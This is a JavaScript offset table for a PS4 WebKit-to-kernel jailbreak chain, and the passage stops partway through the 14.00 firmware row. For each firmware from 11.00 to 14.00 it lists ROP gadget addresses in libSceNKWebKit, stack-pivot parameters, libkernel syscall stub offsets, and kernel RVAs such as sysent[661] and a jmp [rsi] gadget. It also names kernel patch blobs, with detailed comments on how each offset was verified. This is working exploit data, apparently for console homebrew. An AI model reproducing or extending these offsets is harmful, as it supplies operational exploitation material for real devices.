export const REQUIRED_KEYS = [
    "fw_status",
    "wk_expm1_builtin", "wk_JSFunction_m_function",
    "wk_POP_RDI_RET", "wk_POP_RSI_RET", "wk_POP_RDX_RET", "wk_POP_RCX_RET",
    "wk_POP_RAX_RET", "wk_POP_R8_RET", "wk_POP_R9_RET", "wk_LEAVE_RET",
    "wk_MOV_QWORD_PTR_RDI_RAX_RET",
    "wk_MOV_RDI_RSI_30_CALL", "wk_POP_RAX_MOV_RAX_JMP_18",
    "wk_PUSH_RBP_MOV_RBP_RSP_10", "wk_MOV_RDI_RAX_8_CALL_20",
    "wk_MOV_RDX_RAX_18_CALL_10", "wk_PUSH_RDX_POP_RSP_RET",
    "pivot_view_sp", "wk_ArrayBuffer_m_impl", "wk_ArrayBuffer_m_contents_m_data",
    "wk___imp___error", "k__error",
    "k_scan_stage1", "k_scan_stage2",
    "k_evf_cv", "k_sysent_661", "k_jmp_rsi",
];
export const OPTIONAL_KEYS = [
    "k_stubs", "wk___imp_pthread_create", "k_pthread_create",
    // Overrides the patch-blob name, which otherwise derives from the firmware
    // key ("13.00" -> patches/1300.bin). Needed when two firmwares share one
    // kernel and therefore one blob.
    "kpatch",
    // Names the firmware this block was copied from. Purely declarative -- no
    // page reads it. tools/checkfw.js needs it: its copy-paste detector flags
    // two firmwares sharing an RVA, and an alias shares EVERY RVA by
    // construction, so without this a correct alias reports as 20 defects and
    // buries a real one.
    "alias_of",
];

export const PS4 = {
    "11.00": {

        fw_status: "state=proven step4q=90/0 reboot=0 kernel_rvas=5/5-vs-dump",

        wk_expm1_builtin:      0x2193f30,

        wk_JSFunction_m_function: 0x28,

        wk_CSSFontFace_vtable: 0x3627aa8,

        wk___imp___error:      0x36e1c68,
        k__error:              0x3370,
        wk___imp_strerror:     0x36e1c98,
        c_strerror:            0x10d00,

        wk_POP_RDI_RET:        0x357a0,
        wk_POP_RAX_RET:        0x4e6a9,

        wk_MOV_RDI_RSI_30_CALL:       0x24dae58,

        wk_POP_RAX_MOV_RAX_JMP_18:    0x11d5d53,

        wk_PUSH_RBP_MOV_RBP_RSP_10:   0x2f1890,

        wk_MOV_RDI_RAX_8_CALL_20:     0x41a81,

        wk_MOV_RDX_RAX_18_CALL_10:    0x90ffe6,

        wk_PUSH_RDX_POP_RSP_RET:      0x1cc607a,

        wk_MOV_QWORD_PTR_RDI_RAX_RET: 0x97db,
        wk_LEAVE_RET:                 0x31f9d,

        wk_POP_RSI_RET:        0x249e2,
        wk_POP_RDX_RET:        0x10d11,
        wk_POP_RCX_RET:        0x71617,

        wk_POP_R8_RET:         0xe53a2,
        wk_POP_R9_RET:         0x6403a1,

        pivot_view_sp:                0x18,

        wk_ArrayBuffer_m_impl:        0x10,

        wk_ArrayBuffer_m_contents_m_data: 0x10,

        k_getpid:                     0x1b280,

        k_scan_stage1:                0x40000,
        k_scan_stage2:                0x60000,

        k_evf_cv:                     0x7fc26f,
        k_sysent_661:                 0x1109350,
        k_jmp_rsi:                    0x71a21,
    },

    "11.50": {
        fw_status: "state=proven step4q=90/0 reboot=0 webkit=step7-20/20-x2 "
            + "kernel_rvas=untested-vs-dump kstr_residue=0x318",

        wk_expm1_builtin:                  0x2587bd0,
        wk_JSFunction_m_function:          0x28,

        wk_POP_RDI_RET:                    0x2445241,
        wk_POP_RSI_RET:                    0x2503c9e,
        wk_POP_RDX_RET:                    0x24cfa22,
        wk_POP_RCX_RET:                    0x24c7ebf,
        wk_POP_RAX_RET:                    0x2554e3f,
        wk_POP_R8_RET:                     0x23bb4bd,
        wk_POP_R9_RET:                     0x1c2cda1,
        wk_LEAVE_RET:                      0x23c3790,
        wk_MOV_QWORD_PTR_RDI_RAX_RET:      0x2445d1a,

        wk_MOV_RDI_RSI_30_CALL:            0x29609f8,
        wk_POP_RAX_MOV_RAX_JMP_18:         0x1c8bbc3,
        wk_PUSH_RBP_MOV_RBP_RSP_10:        0x1645270,
        wk_MOV_RDI_RAX_8_CALL_20:          0x1e3f795,
        wk_MOV_RDX_RAX_18_CALL_10:         0x1dea16a,
        wk_PUSH_RDX_POP_RSP_RET:           0x2abe00a,

        pivot_view_sp:                     0x38,
        wk_ArrayBuffer_m_impl:             0x10,
        wk_ArrayBuffer_m_contents_m_data:  0x10,

        wk___imp___error:                  0x3cbcc98,
        k__error:                          0x183c0,

        wk___imp_pthread_create:           0x3cbdbb8,
        k_pthread_create:                  0xa1d0,

        k_stubs: {
            3: 0x2c170,
            4: 0x2b8d0,
            5: 0x2b970,
            6: 0x2d620,
            20: 0x2cb70,
            23: 0x2b6f0,
            24: 0x2d5e0,
            25: 0x2b4d0,
            30: 0x2c9d0,
            54: 0x2cff0,
            92: 0x2b650,
            97: 0x2d050,
            98: 0x2b5f0,
            104: 0x2d380,
            105: 0x2b490,
            106: 0x2d480,
            118: 0x2b2f0,
            135: 0x2c280,
            240: 0x2d4c0,
            331: 0x2c6b0,
            432: 0x2b510,
            466: 0x2cc70,
            487: 0x2ba80,
            488: 0x2bd10,
            538: 0x2b430,
            539: 0x2b4f0,
            544: 0x2beb0,
            545: 0x2ca30,
            632: 0x2d090,
            633: 0x2d840,
            662: 0x2ccb0,
            663: 0x2c3e0,
            664: 0x2d740,
            666: 0x2d540,
            669: 0x2bdf0,
        },
        k_scan_stage1:                     0x40000,
        k_scan_stage2:                     0x60000,

        k_evf_cv:                          0x784318,
        k_sysent_661:                      0x110a760,
        k_jmp_rsi:                         0x704d5,

    },
    "12.00": {
        fw_status: "state=UNTESTED-on-hardware webkit=offline-from-sprx "
            + "anchor=findcaller-validated-on-11.50 "
            + "kernel_rvas=verified-vs-kernel_1202.elf kpatch=10/10-sites-verified",

        wk_expm1_builtin:                   0x2585090,
        wk_JSFunction_m_function:           0x28,

        wk_POP_RDI_RET:                     0x4902f,
        wk_POP_RSI_RET:                     0x10e37,
        wk_POP_RDX_RET:                     0xf7a,
        wk_POP_RCX_RET:                     0x53c0b,
        wk_POP_RAX_RET:                     0x22f53,
        wk_POP_R8_RET:                      0x22f52,
        wk_POP_R9_RET:                      0x60b6c1,
        wk_LEAVE_RET:                       0x11823,
        wk_MOV_QWORD_PTR_RDI_RAX_RET:       0x2b5cb,
        wk_PUSH_RDX_POP_RSP_RET:            0x2abb03a,
        wk_MOV_RDI_RSI_30_CALL:             0x295dcd8,
        wk_POP_RAX_MOV_RAX_JMP_18:          0x8e4873,
        wk_PUSH_RBP_MOV_RBP_RSP_10:         0x285e10,
        wk_MOV_RDI_RAX_8_CALL_20:           0x6c7b0d,
        wk_MOV_RDX_RAX_18_CALL_10:          0xd37cca,

        pivot_view_sp:                      0x38,
        wk_ArrayBuffer_m_impl:              0x10,
        wk_ArrayBuffer_m_contents_m_data:   0x10,

        wk___imp___error:                   0x3cbcc48,
        k__error:                           0x299c0,
        wk___imp_pthread_create:            0x3cbdb80,
        k_pthread_create:                   0x24e00,

        k_stubs: {
            3: 0x2c160,
            4: 0x2b8c0,
            5: 0x2b960,
            6: 0x2d610,
            20: 0x2cb60,
            23: 0x2b6e0,
            24: 0x2d5d0,
            25: 0x2b4c0,
            30: 0x2c9c0,
            54: 0x2cfe0,
            92: 0x2b640,
            97: 0x2d040,
            98: 0x2b5e0,
            104: 0x2d370,
            105: 0x2b480,
            106: 0x2d470,
            118: 0x2b2e0,
            135: 0x2c270,
            240: 0x2d4b0,
            331: 0x2c6a0,
            432: 0x2b500,
            466: 0x2cc60,
            487: 0x2ba70,
            488: 0x2bd00,
            538: 0x2b420,
            539: 0x2b4e0,
            544: 0x2bea0,
            545: 0x2ca20,
            632: 0x2d080,
            633: 0x2d830,
            662: 0x2cca0,
            663: 0x2c3d0,
            664: 0x2d730,
            666: 0x2d530,
            669: 0x2bde0,
        },
        k_scan_stage1:                      0x40000,
        k_scan_stage2:                      0x60000,

        k_evf_cv:                           0x784798,
        k_sysent_661:                       0x110a760,
        k_jmp_rsi:                          0x47b31,
    },
    "13.00": {
        fw_status: "state=proven step10=32/0-x3 reboot=0 webkit=step7-20/20 anchor=findcaller kernel_rvas=verified-on-hardware kpatch=1300.bin-10-sites-verified bug=poops",

        wk_expm1_builtin:                   0x2586880,
        wk_JSFunction_m_function:           0x28,

        wk_POP_RDI_RET:                     0x5c480,
        wk_POP_RSI_RET:                     0x6e45e,
        wk_POP_RDX_RET:                     0x12c5ba,
        wk_POP_RCX_RET:                     0x1bade,
        wk_POP_RAX_RET:                     0x10504,
        wk_POP_R8_RET:                      0x9b311,
        wk_POP_R9_RET:                      0x1dcfb1,
        wk_LEAVE_RET:                       0x182f7,
        wk_MOV_QWORD_PTR_RDI_RAX_RET:       0x548b,
        wk_PUSH_RDX_POP_RSP_RET:            0x2abccaa,
        wk_MOV_RDI_RSI_30_CALL:             0x295f948,
        wk_POP_RAX_MOV_RAX_JMP_18:          0x1d989e3,
        wk_PUSH_RBP_MOV_RBP_RSP_10:         0x25bae0,
        wk_MOV_RDI_RAX_8_CALL_20:           0x4a0406,
        wk_MOV_RDX_RAX_18_CALL_10:          0x1ec3ada,

        pivot_view_sp:                      0x38,
        wk_ArrayBuffer_m_impl:              0x10,
        wk_ArrayBuffer_m_contents_m_data:   0x10,

        wk___imp___error:                   0x3cb8cc8,
        wk___imp_memcmp:                    0x3cb8f90,
        k__error:                           0x26420,
        wk___imp_pthread_create:            0x3cb9c00,
        k_pthread_create:                   0x10110,
        k_pause_mutex_internal:             0x35d90,
        k_smp_flag:                         0x8deb0,

        k_stubs: {
            3: 0x2c170,
            4: 0x2b8d0,
            5: 0x2b970,
            6: 0x2d620,
            20: 0x2cb70,
            23: 0x2b6f0,
            24: 0x2d5e0,
            25: 0x2b4d0,
            30: 0x2c9d0,
            54: 0x2cff0,
            92: 0x2b650,
            97: 0x2d050,
            98: 0x2b5f0,
            104: 0x2d380,
            105: 0x2b490,
            106: 0x2d480,
            118: 0x2b2f0,
            135: 0x2c280,
            240: 0x2d4c0,
            331: 0x2c6b0,
            432: 0x2b510,
            466: 0x2cc70,
            487: 0x2ba80,
            488: 0x2bd10,
            538: 0x2b430,
            539: 0x2b4f0,
            544: 0x2beb0,
            545: 0x2ca30,
            632: 0x2d090,
            633: 0x2d840,
            662: 0x2ccb0,
            663: 0x2c3e0,
            664: 0x2d740,
            666: 0x2d540,
            669: 0x2bdf0,
        },
        k_scan_stage1:                      0x40000,
        k_scan_stage2:                      0x60000,

        k_kl_lock:                          0xe6c20,

        k_evf_cv:                           0x0,
        k_sysent_661:                       0x110a760,
        k_jmp_rsi:                          0x47b31,
    },
    "13.50": {

        fw_status: "state=UNTESTED-on-hardware bug=poops "
            + "webkit=same-build-as-13.00-verified-15/15-gadgets+2/2-imports "
            + "libkernel=derived-control-passed-35/35 "
            + "kernel=k_kl_lock-carried-from-13.00-SELF-CHECKING "
            + "blob=patches/1352.bin-BUILT-FROM-THE-13.52-IMAGE-NEVER-RUN "
            + "note=no-13.5x-kernel-bug-exists-so-stage9-is-unreachable-today",

        // ---- WebKit -------------------------------------------------
        // Carried from 13.00, and that is a measurement rather than a
        // hope. All 15 gadget RVAs below were read out of the 13.50
        // libSceNKWebKit and put through the chain's OWN acceptance rule
        // (chain_lapse.js:345-355, including its REX tolerance): 15/15
        // carry the right bytes. Four of them -
        // wk_PUSH_RDX_POP_RSP_RET, wk_MOV_RDI_RSI_30_CALL,
        // wk_POP_RAX_MOV_RAX_JMP_18 and wk_MOV_RDX_RAX_18_CALL_10 -
        // occur EXACTLY ONCE in the whole 70MB binary and sit at exactly
        // the addresses 13.00 names. The two import slots were
        // re-derived independently from the SPRX relocation table (a
        // method that reproduces 12.02 and 12.52 exactly) and also match
        // 13.00. wk_expm1_builtin is the one value that is not a byte
        // pattern; at 0x2586880 the 13.50 binary has a real prologue
        // (55 48 89 e5) and the single GOT reference in its first 0x120
        // bytes sits 0x5E0 below wk___imp___error - the SAME delta the
        // known-good 12.02 and 12.52 values produce.
        wk_expm1_builtin:                    0x2586880,
        wk_JSFunction_m_function:            0x28,
        wk_POP_RDI_RET:                      0x5c480,
        wk_POP_RSI_RET:                      0x6e45e,
        wk_POP_RDX_RET:                      0x12c5ba,
        wk_POP_RCX_RET:                      0x1bade,
        wk_POP_RAX_RET:                      0x10504,
        wk_POP_R8_RET:                       0x9b311,
        wk_POP_R9_RET:                       0x1dcfb1,
        wk_LEAVE_RET:                        0x182f7,
        wk_MOV_QWORD_PTR_RDI_RAX_RET:        0x548b,
        wk_PUSH_RDX_POP_RSP_RET:             0x2abccaa,
        wk_MOV_RDI_RSI_30_CALL:              0x295f948,
        wk_POP_RAX_MOV_RAX_JMP_18:           0x1d989e3,
        wk_PUSH_RBP_MOV_RBP_RSP_10:          0x25bae0,
        wk_MOV_RDI_RAX_8_CALL_20:            0x4a0406,
        wk_MOV_RDX_RAX_18_CALL_10:           0x1ec3ada,
        pivot_view_sp:                       0x38,
        wk_ArrayBuffer_m_impl:               0x10,
        wk_ArrayBuffer_m_contents_m_data:    0x10,
        wk___imp___error:                    0x3cb8cc8,
        wk___imp_memcmp:                     0x3cb8f90,
        wk___imp_pthread_create:             0x3cb9c00,

        // ---- libkernel_web ------------------------------------------
        // Derived from the 13.50 dump. Control: the identical scan
        // reproduced 12.02's k_stubs 35/35 before any of this was
        // believed, and nid.py - a completely different mechanism,
        // reading the NID export table - independently agrees on getpid
        // at 0x2cb70. Every stub is exactly +0x10 from its 12.02 twin.
        k__error:                            0x1a0f0,
        k_pthread_create:                    0x21790,
        k_pause_mutex_internal:              0x35d90,
        k_smp_flag:                          0x8deb0,
        k_scan_stage1:                       0x40000,
        k_scan_stage2:                       0x60000,
        k_stubs: {
            3: 0x2c170, 4: 0x2b8d0, 5: 0x2b970, 6: 0x2d620,
            20: 0x2cb70, 23: 0x2b6f0, 24: 0x2d5e0, 25: 0x2b4d0,
            30: 0x2c9d0, 54: 0x2cff0, 92: 0x2b650, 97: 0x2d050,
            98: 0x2b5f0, 104: 0x2d380, 105: 0x2b490, 106: 0x2d480,
            118: 0x2b2f0, 135: 0x2c280, 240: 0x2d4c0, 331: 0x2c6b0,
            432: 0x2b510, 466: 0x2cc70, 487: 0x2ba80, 488: 0x2bd10,
            538: 0x2b430, 539: 0x2b4f0, 544: 0x2beb0, 545: 0x2ca30,
            632: 0x2d090, 633: 0x2d840, 662: 0x2ccb0, 663: 0x2c3e0,
            664: 0x2d740, 666: 0x2d540, 669: 0x2bdf0,
        },

        // ---- kernel -------------------------------------------------
        // k_kl_lock is IDENTICAL across 12.50, 12.52 and 13.00 - every
        // firmware the poops chain supports - so it is carried forward.
        // It is only ever used as kernelBase = kl_lock - k_kl_lock, a
        // read, never a write target, and chain_poops.js:1057 checks the
        // result is 0x4000-aligned. A wrong value here therefore shows up
        // as a visible PROOF-FAIL, not as a silently wrong kernel base.
        k_kl_lock:                           0xe6c20,

        // 0 on every poops firmware: the chain recovers off_kstr at run
        // time and only compares against this. 12.50, 12.52 and 13.00 all
        // carry 0 for the same reason.
        k_evf_cv:                            0,

        // k_sysent_661 and k_jmp_rsi were deliberately absent while they would
        // have been a guess. They are no longer a guess: both were recovered
        // FROM THE 13.52 KERNEL IMAGE itself, not carried from 13.00.
        //
        //   k_sysent_661  sysent was located structurally - the only run of
        //     >=8 records with stride 0x30, sy_narg <= 8 and a .text sy_call
        //     is 680 entries long and starts at RVA 0x1102B70. Entry 661 is
        //     therefore 0x1102B70 + 661*0x30 = 0x110A760, and it reads
        //     narg=4 thrcnt=1 with an in-image sy_call - exactly the shape
        //     stage 9 checks. (13.00 carries the same RVA, which is a
        //     coincidence worth noting, not the reason for the value.)
        //
        //   k_jmp_rsi     any `FF 26` = `jmp qword [rsi]` byte pair in .text
        //     works, because control leaves at that instruction and nothing
        //     after it is executed. 0x4D6D0 was byte-verified to be FF 26.
        //
        // 25/25 of the sites 1352.bin writes were byte-verified in the 13.52
        // image to hold the expected ORIGINAL instruction (72/76/74/75 short
        // Jcc, 0f84/0f85/0f82 near Jcc, 0x33 prot masks, ffffffff immediate).
        // The 13.00 -> 13.52 delta is NOT uniform: 0 in the syscall page,
        // +0xC0 in kern_copy/dynlib/vm-object, +0x760 vm_map, +0x7D0
        // kern_prot, +0x840 sysVeri. Nothing here was slid.
        //
        // ARMED, BUT UNREACHABLE TODAY, AND SELF-CHECKED IF IT EVER IS:
        //   * Poops is patched on 13.5x, so the chain never reaches stage 9
        //     on this firmware. kpatch being set changes nothing until a
        //     13.5x kernel R/W exists.
        //   * chain_poops.js:2186 is a hard gate, not a report:
        //       if (gadgetOk && sysentOk && sitesOk) { ...map, arm, kexec... }
        //     gadgetOk needs FF 26 at k_jmp_rsi, sysentOk needs a sane
        //     sysent[661], and sitesOk needs EVERY site the blob touches to
        //     currently hold a short Jcc (0x70..0x7f) or already be 0xEB.
        //     A wrong offset table fails those checks and nothing is mapped,
        //     armed or executed.
        // 13.50 NOW HAS ITS OWN BLOB. 1350.bin was built from 1350k.elf by
        // relocating every 1352.bin site BY CONTENT (28/28 CONFIRMED, both
        // images read). THREE distinct deltas exist - 0x0, -0xA0 and -0x400 -
        // so a global shift would have been wrong; notably bcopy @0xacd is
        // delta 0 while its seven copy-guard siblings are -0xA0.
        // k_sysent_661 and k_jmp_rsi are UNCHANGED between 13.50 and 13.52 and
        // were both verified against 1350k.elf (sysent[661] sits at the same
        // VA 0xFFFFFFFF8330A760, narg=4 thrcnt=1).
        // The sitesOk gate still stands in front of all of this - do not weaken it.
        k_sysent_661:                       0x110a760,
        k_jmp_rsi:                          0x4d6d0,
        kpatch:                             "1350.bin",
    },
    "12.50": {
        fw_status: "state=UNTESTED-on-hardware "
            + "webkit=addfw-from-decrypted-12.50-modules (15/15 gadgets, 35/35 stubs) "
            + "anchor=findcaller-offline (self-check reproduces the known 11.50 and "
            + "12.00 anchors) "
            + "kernel_rvas=asserted-by-supplied-table UNVERIFIED (no 12.50 kernel dump; "
            + "equal to 13.00's row, which came from the same table) "
            + "kpatch=1250.bin bug=poops",

        wk_expm1_builtin:                   0x2585110,   // the anchor
        wk_JSFunction_m_function:           0x28,

        wk_POP_RDI_RET:                     0x4902f,   // 5f c3
        wk_POP_RSI_RET:                     0x10e37,   // 5e c3
        wk_POP_RDX_RET:                     0x771ea,   // 5a c3
        wk_POP_RCX_RET:                     0x5def9,   // 59 c3
        wk_POP_RAX_RET:                     0x22f53,   // 58 c3
        wk_POP_R8_RET:                      0x22f52,   // 47 58 c3
        wk_POP_R9_RET:                      0x60b6c1,   // 47 59 c3
        wk_LEAVE_RET:                       0x77caa,   // c9 c3
        wk_MOV_QWORD_PTR_RDI_RAX_RET:       0x2b5cb,   // 48 89 07 c3
        wk_PUSH_RDX_POP_RSP_RET:            0x2abb0ba,   // 52 5c c3
        wk_MOV_RDI_RSI_30_CALL:             0x295dd58,   // 48 8b 7e 30 48 8b 07 ff 10
        wk_POP_RAX_MOV_RAX_JMP_18:          0x8e4873,   // 58 48 8b 07 ff 60 18
        wk_PUSH_RBP_MOV_RBP_RSP_10:         0x285e10,   // 55 48 89 e5 48 8b 07 ff 50 10
        wk_MOV_RDI_RAX_8_CALL_20:           0x6c7b0d,   // 48 8b 78 08 48 8b 07 ff 50 20
        wk_MOV_RDX_RAX_18_CALL_10:          0xd37cca,   // 48 8b 50 38 48 8b 07 ff 50 10

        pivot_view_sp:                      0x38,   // read off G4's displacement
        wk_ArrayBuffer_m_impl:              0x10,
        wk_ArrayBuffer_m_contents_m_data:   0x10,

        wk___imp___error:                   0x3cb4c48,
        k__error:                           0xd9d0,
        wk___imp_pthread_create:            0x3cb5b80,
        k_pthread_create:                   0x23d20,

        k_stubs: {
            3: 0x2c160,   // read
            4: 0x2b8c0,   // write
            5: 0x2b960,   // open
            6: 0x2d610,   // close
            20: 0x2cb60,   // getpid
            23: 0x2b6e0,   // setuid
            24: 0x2d5d0,   // getuid
            25: 0x2b4c0,   // geteuid
            30: 0x2c9c0,   // accept
            54: 0x2cfe0,   // ioctl
            92: 0x2b640,   // fcntl
            97: 0x2d040,   // socket
            98: 0x2b5e0,   // connect
            104: 0x2d370,   // bind
            105: 0x2b480,   // setsockopt
            106: 0x2d470,   // listen
            118: 0x2b2e0,   // getsockopt
            135: 0x2c270,   // socketpair
            240: 0x2d4b0,   // nanosleep
            331: 0x2c6a0,   // sched_yield
            432: 0x2b500,   // thr_self
            466: 0x2cc60,   // rtprio_thread
            487: 0x2ba70,   // cpuset_getaffinity
            488: 0x2bd00,   // cpuset_setaffinity
            538: 0x2b420,   // evf_create
            539: 0x2b4e0,   // evf_delete
            544: 0x2bea0,   // evf_set
            545: 0x2ca20,   // evf_clear
            632: 0x2d080,   // thr_suspend_ucontext
            633: 0x2d830,   // thr_resume_ucontext
            662: 0x2cca0,   // aio_multi_delete
            663: 0x2c3d0,   // aio_multi_wait
            664: 0x2d730,   // aio_multi_poll
            666: 0x2d530,   // aio_multi_cancel
            669: 0x2bde0,   // aio_submit_cmd
        },
        k_scan_stage1:                      0x40000,
        k_scan_stage2:                      0x60000,

        // KERNEL RVAs -- not derivable from userland modules. These are the
        // supplied 12.50 table, which is identical to our 13.00 row on every
        // key we carry. Not independently verified: there is no 12.50 kernel
        // dump here. step4q byte-gates sysent/jmp before firing either.
        //
        // The table also carries PRISON0 and ROOTVNODE. We deliberately do NOT
        // store those -- chain_poops.js:1722 reads prison0 out of the live
        // kernel via curproc->ucred->cr_prison, so a wrong constant cannot
        // exist to be wrong. Its EVF_OFFSET/TARGET_ID_OFFSET are 0 because
        // netctrl does not use them, which matches k_evf_cv below.
        k_evf_cv:                           0x0,      // unused by poops
        k_sysent_661:                       0x110a760,
        k_jmp_rsi:                          0x47b31,
        k_kl_lock:                          0xe6c20,  // kernel_base = kl_lock - this
    },
};

// 12.02 IS 12.00 for everything this table describes. The 12.00 block's own
// fw_status reads "kernel_rvas=verified-vs-kernel_1202.elf" -- those offsets
// were derived from the 12.02 kernel in the first place. Same WebKit gadgets,
// same kernel RVAs, same ten patch sites, so it takes the same blob
// (patches/1200.bin) rather than a 1202.bin that does not exist.
//
// A copy rather than a shared reference, so its fw_status can say where the
// data came from without rewriting 12.00's.
PS4["12.02"] = Object.assign({}, PS4["12.00"], {
    alias_of: "12.00",
    fw_status: "state=UNTESTED-on-hardware shares=12.00 "
        + "kernel_rvas=verified-vs-kernel_1202.elf (this firmware) "
        + "kpatch=1200.bin-10-sites-verified bug=lapse",
    kpatch: "1200.bin",
});

// 12.52 IS 12.50, per the supplied table -- same kernel row, and the WebKit
// side is taken from the single Lib_dump/12.50 module set because that is the
// only 12.5x dump we have. The kernel half of that claim is consistent with
// what we already believed (12.50's row equals 13.00's); the WebKit half is an
// ASSERTION, not a measurement. If a 12.52 libSceNKWebKit.sprx ever turns up,
// re-derive with tools/addfw.js and compare -- a moved anchor would fail at
// stage 1, loudly and harmlessly, rather than corrupting anything.
//
// Takes patches/1250.bin, since a 1252.bin does not exist.
PS4["12.52"] = Object.assign({}, PS4["12.50"], {
    alias_of: "12.50",
    fw_status: "state=UNTESTED-on-hardware shares=12.50 "
        + "webkit=assumed-identical-to-12.50 (no 12.52 module dump) "
        + "kernel_rvas=asserted-by-supplied-table UNVERIFIED "
        + "kpatch=1250.bin bug=poops",
    kpatch: "1250.bin",
});

// 13.52 IS 13.50 for the WebKit / userland side -- 13.52 is a minor patch of
// 13.50 and shares its libSceNKWebKit build generation. This alias exists so
// the userland/reachability probes (chain_userland / chain_afunix) can
// establish the R/W primitive + syscall machine on a 13.52 console; without it
// offsetsFor returns off=null and the chain exits right after printing FW.
// The KERNEL half is deliberately NOT covered (no 1352.bin, Poops patched on
// 13.5x) so kernel stages will not run. If 13.52's WebProcess binary differs
// from 13.50's, the gadget-byte check fails at stage 1 loudly and harmlessly
// (fatal -> clean return) rather than corrupting anything -- then a real 13.52
// libSceNKWebKit dump is needed via tools/addfw.js.
PS4["13.52"] = Object.assign({}, PS4["13.50"], {
    alias_of: "13.50",
    fw_status: "state=UNTESTED-on-hardware shares=13.50 "
        + "webkit=assumed-identical-to-13.50 (no 13.52 module dump) "
        + "kernel=1352.bin-built-from-THIS-firmware-image-25/25-sites-verified "
        + "note=Poops-is-patched-on-13.5x-so-stage9-is-unreachable-until-a-"
        + "13.5x-kernel-bug-exists",
    // kpatch MUST be overridden explicitly. This row Object.assign-inherits
    // from 13.50, and 13.50 now carries "1350.bin" - without this line a 13.52
    // console would be handed the 13.50 blob, whose 19 relocated disp32 fields
    // point at the wrong RVAs for this firmware.
    kpatch: "1352.bin",
});

// ---------------------------------------------------------------------------
// 14.00  -- built 2026-09-19 from a real 14.00 system dump (E:\Ps4-expoit\jb\X).
//
// IDENTITY, PROVEN BEFORE ANY OFFSET WAS COPIED:
//   Sony build ID  W:/Build/J02699045  appears in BOTH this dump's
//   libkernel_web.sprx and NKWebProcess.self, and in the 14.00 kernel
//   (1400_ps4k.elf). 13.50 is J0269609 and 13.52 is J0269790, so this dump is
//   neither. => the dump IS 14.00.
//
// WebKit: libSceNKWebKit.sprx in the 14.00 dump is BYTE-IDENTICAL to the 13.50
//   copy -- same 70,255,992 bytes, same sha256 48fa2ace61dfb459... Sony shipped
//   the same WebKit build. So every wk_* RVA below is carried over as a
//   MEASUREMENT, not an assumption; 16/16 were additionally re-read out of the
//   14.00 file and each carries exactly the instruction its name claims.
//
// libkernel_web: a DIFFERENT build (J0269904), so nothing here was carried.
//   k__error and k_pthread_create were resolved through the module's own NID
//   export table: take the NID of the symbol sitting at the recorded 13.50 RVA,
//   then look that same NID up in the 14.00 module. Symbol sizes match too.
//     k__error          9BcDykPmo1I#C#A  0x1a0f0 -> 0x25e70  (size 0x69 both)
//     k_pthread_create  OxhIB8LB-PQ#D#A  0x21790 -> 0x214d0  (size 0xe  both)
//   A content-similarity search had ranked 0x25e70 first for k__error but only
//   at 96/192 against a runner-up of 90 -- too weak to accept. It was right,
//   but the export table is what proves it. Do not accept the weak match next
//   time; use the NID.
//
// k_stubs: scanned with the exact stub shape
//     48 C7 C0 <nr:imm32> | 49 89 CA | 0F 05 | 72 01 | C3
//   CONTROL: the same scanner reproduces all 35 recorded 13.50 entries exactly.
//   14.00 carries 293 stubs, the identical syscall set as 13.50, and EVERY ONE
//   is exactly -16 from its 13.50 RVA. The 35 below are the same 35 the 13.50
//   row lists, so the two rows can be diffed line by line.
//
// k_smp_flag is deliberately ABSENT: it lives in .bss (past filesz) and carries
//   no export symbol, so there is no evidence for it in the file. The reader at
//   chain_afunix.js:2636 checks for it and self-disables. Guessing it would put
//   a read at an address nobody verified.
// k_kl_lock is ABSENT for the same reason -- the kqueue route was never derived
//   on 14.00. chain_1352.js:1259 logs KQUEUE-SKIPPED and moves on.
// ---------------------------------------------------------------------------
PS4["14.00"] = {

    fw_status: "state=DEVICE-CONFIRMED-2026-09-19 pass=6 fail=0 "
        + "device=uid=1-pid=72-webkit@82088c000-libkernel@82e518000-"
        + "arbitrary-read-canary-0x1352a11e-write-canary-0x534f4e59-restored-"
        + "35/35-stubs-accepted-0-rejected-15/15-gadgets-gated-"
        + "chain-own-scan-found-296-stubs-max-677 "
        + "dump=J02699045-verified-against-the-14.00-kernel "
        + "webkit=BYTE-IDENTICAL-to-13.50-sha256-48fa2ace-16/16-gadgets-re-read "
        + "libkernel=J0269904-re-derived-k__error+k_pthread_create-by-NID-"
        + "35/35-stub-control-all-stubs-exactly-minus-16 "
        + "kernel=1400.bin-27/27-sites-derived-TWICE-from-13.50-and-13.52-"
        + "triangle-closes-28/28-NEVER-EXECUTED "
        + "note=NO-ring-0-route-exists-on-14.00-663-is-gated-by-nreq==1-so-the-"
        + "kernel-stages-are-unreachable-this-row-buys-USERLAND-and-RECON-ONLY",

    // ---- WebKit (byte-identical file to 13.50 -- carried, then re-verified) --
    wk_expm1_builtin:                    0x2586880,
    wk_JSFunction_m_function:            0x28,
    wk_POP_RDI_RET:                      0x5c480,
    wk_POP_RSI_RET:                      0x6e45e,
    wk_POP_RDX_RET:                      0x12c5ba,
    wk_POP_RCX_RET:                      0x1bade,
    wk_POP_RAX_RET:                      0x10504,
    wk_POP_R8_RET:                       0x9b311,
    wk_POP_R9_RET:                       0x1dcfb1,
    wk_LEAVE_RET:                        0x182f7,
    wk_MOV_QWORD_PTR_RDI_RAX_RET:        0x548b,
    wk_PUSH_RDX_POP_RSP_RET:             0x2abccaa,
    wk_MOV_RDI_RSI_30_CALL:              0x295f948,
    wk_POP_RAX_MOV_RAX_JMP_18:           0x1d989e3,
    wk_PUSH_RBP_MOV_RBP_RSP_10:          0x25bae0,
    wk_MOV_RDI_RAX_8_CALL_20:            0x4a0406,
    wk_MOV_RDX_RAX_18_CALL_10:           0x1ec3ada,
    pivot_view_sp:                       0x38,
    wk_ArrayBuffer_m_impl:               0x10,
    wk_ArrayBuffer_m_contents_m_data:    0x10,
    wk___imp___error:                    0x3cb8cc8,
    wk___imp_memcmp:                     0x3cb8f90,
    wk___imp_pthread_create:             0x3cb9c00,

    // ---- libkernel_web (J0269904 -- re-derived, nothing carried) ------------
    k__error:                            0x25e70,
    k_pthread_create:                    0x214d0,
    k_pause_mutex_internal:              0x35d80,
    k_scan_stage1:                       0x40000,
    k_scan_stage2:                       0x60000,
    k_stubs: {
        3: 0x2c160, 4: 0x2b8c0, 5: 0x2b960, 6: 0x2d610,
        20: 0x2cb60, 23: 0x2b6e0, 24: 0x2d5d0, 25: 0x2b4c0,
        30: 0x2c9c0, 54: 0x2cfe0, 92: 0x2b640, 97: 0x2d040,
        98: 0x2b5e0, 104: 0x2d370, 105: 0x2b480, 106: 0x2d470,
        118: 0x2b2e0, 135: 0x2c270, 240: 0x2d4b0, 331: 0x2c6a0,
        432: 0x2b500, 466: 0x2cc60, 487: 0x2ba70, 488: 0x2bd00,
